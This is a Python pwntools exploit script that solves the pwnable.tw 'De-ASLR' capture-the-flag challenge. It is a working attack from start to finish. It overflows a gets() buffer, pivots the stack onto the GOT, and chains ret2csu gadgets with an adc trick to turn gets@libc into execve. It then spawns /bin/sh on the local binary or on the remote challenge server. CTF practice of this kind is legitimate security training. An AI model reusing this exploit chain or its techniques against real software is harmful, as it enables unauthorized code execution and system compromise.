#!/usr/bin/env python3
# pwnable.tw De-ASLR - leakless ret2csu + GOT pivot + adc arithmetic
#
# The binary imports only gets(), has full RELRO and no output function.
# Plan:
#   1. overflow main's stack buffer, call gets() again to stage a ROP chain
#      into .data (0x601000), then pivot rsp onto the GOT with pop rsp.
#   2. the pop-rsp gadget's pops read gets@got (0x600ff0) into r14.
#   3. jump into __libc_csu_init's prologue at push r14: since rsp is in
#      .data, this stores gets@libc into a known .data slot; the csu
#      epilogue returns to our next stage.
#   4. ret2csu sets edx = execve - gets and rbp = slot - 0x48, then the
#      adc [rbp+0x48], edx gadget turns the stored gets@libc into execve@libc.
#   5. ret2csu calls [slot] with rdi = "/bin/sh", rsi = rdx = 0.
import sys
from pwn import *

context(arch='amd64', os='linux', log_level='info')

binary = ELF('deaslr', checksec=0)

POP_RDI    = 0x4005c3   # pop rdi ; ret
POP_RBP    = 0x4004a0   # pop rbp ; ret
LEAVE_RET  = 0x400554   # leave ; ret
POP_RSP    = 0x4005bd   # pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret
POP6       = 0x4005ba   # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
CSU_CALL   = 0x4005a0   # mov rdx,r13 ; mov rsi,r14 ; mov edi,r15d ; call [r12+rbx*8]
PUSH_R14   = 0x400562   # push r14 ; ... (__libc_csu_init prologue)
ADC        = 0x4004f8   # adc dword [rbp+0x48], edx ; mov ebp,esp ; call deregister
GETS_PLT   = 0x400430
INIT_ARRAY = 0x600dc0   # [INIT_ARRAY] = frame_dummy (safe call target)
GMON_JMP   = 0x600fe8   # __gmon_start__@got.plt (0)
GETS_GOT   = 0x600ff0
DATA       = 0x601000
SLOT       = 0x601100   # gets@libc stored here, later execve@libc
BIN_SH     = 0x601500


def build(libc):
    delta = (libc.symbols['execve'] - libc.symbols['gets']) & 0xffffffff

    # Stage 1: overflow -> gets(DATA) -> pivot rsp to GOT
    stage1 = flat({
        0x10: b'B' * 8,        # junk saved rbp
        0x18: POP_RDI,
        0x20: DATA,
        0x28: GETS_PLT,
        0x30: POP_RSP,
        0x38: GMON_JMP,       # rsp = 0x600fe8:
                              #   pop r13 <- [0x600fe8] = 0
                              #   pop r14 <- [0x600ff0] = gets@libc
                              #   pop r15 <- [0x600ff8] = 0
                              #   ret     <- [0x601000]
    })

    # Stage 2: written by the second gets() at 0x601000
    stage2 = flat({
        0x000: POP_RBP,
        0x008: SLOT - 8,      # rbp for leave; ret
        0x010: LEAVE_RET,     # rsp = SLOT-8; pop rbp; ret -> [SLOT]
        0x0f8: 0,             # junk rbp popped by leave
        0x100: PUSH_R14,      # push r14 -> [SLOT] = gets@libc
        0x108: 0,             # consumed by csu epilogue pop r15
        0x110: POP6,          # continuation after the csu prologue
        0x118: 0,             # rbx = 0
        0x120: 1,             # rbp = 1  (loop count)
        0x128: INIT_ARRAY,    # r12 -> call frame_dummy
        0x130: delta,         # r13 -> rdx = execve - gets
        0x138: 0,             # r14 -> rsi
        0x140: 0,             # r15 -> edi
        0x148: CSU_CALL,
        0x150: 0,             # skipped by add rsp, 8
        0x158: 0,             # rbx
        0x160: SLOT - 0x48,   # rbp -> adc [rbp+0x48] targets SLOT
        0x168: 0,             # r12
        0x170: 0,             # r13
        0x178: 0,             # r14
        0x180: 0,             # r15
        0x188: ADC,           # [SLOT] = execve@libc
        0x190: 0,             # popped by pop rbp in the dtors path
        0x198: POP6,
        0x1a0: 0,             # rbx
        0x1a8: 1,             # rbp
        0x1b0: SLOT,          # r12 -> call [SLOT] = execve
        0x1b8: 0,             # r13 -> rdx = 0
        0x1c0: 0,             # r14 -> rsi = 0
        0x1c8: BIN_SH,        # r15 -> edi = "/bin/sh"
        0x1d0: CSU_CALL,
        0x500: b'/bin/sh\x00',
    }, length=0x508)

    assert b'\n' not in stage1 and b'\n' not in stage2
    return stage1, stage2


def main():
    args = sys.argv[1:]
    remote_mode = '-r' in args
    cmd = args[args.index('-c') + 1] if '-c' in args else None

    if remote_mode:
        p = remote('chall.pwnable.tw', 10402)
        libc = ELF('libc_64.so.6', checksec=0)
    else:
        p = binary.process(env={})
        libc_path = next(k for k in p.libs() if 'libc.so.6' in k)
        libc = ELF(libc_path, checksec=0)

    stage1, stage2 = build(libc)
    p.send(stage1 + b'\n' + stage2 + b'\n')

    if cmd:
        p.sendline(cmd.encode())
        p.sendline(b'exit')
        print(p.recvall(timeout=5).decode(errors='replace'))
    else:
        p.interactive()


if __name__ == '__main__':
    main()
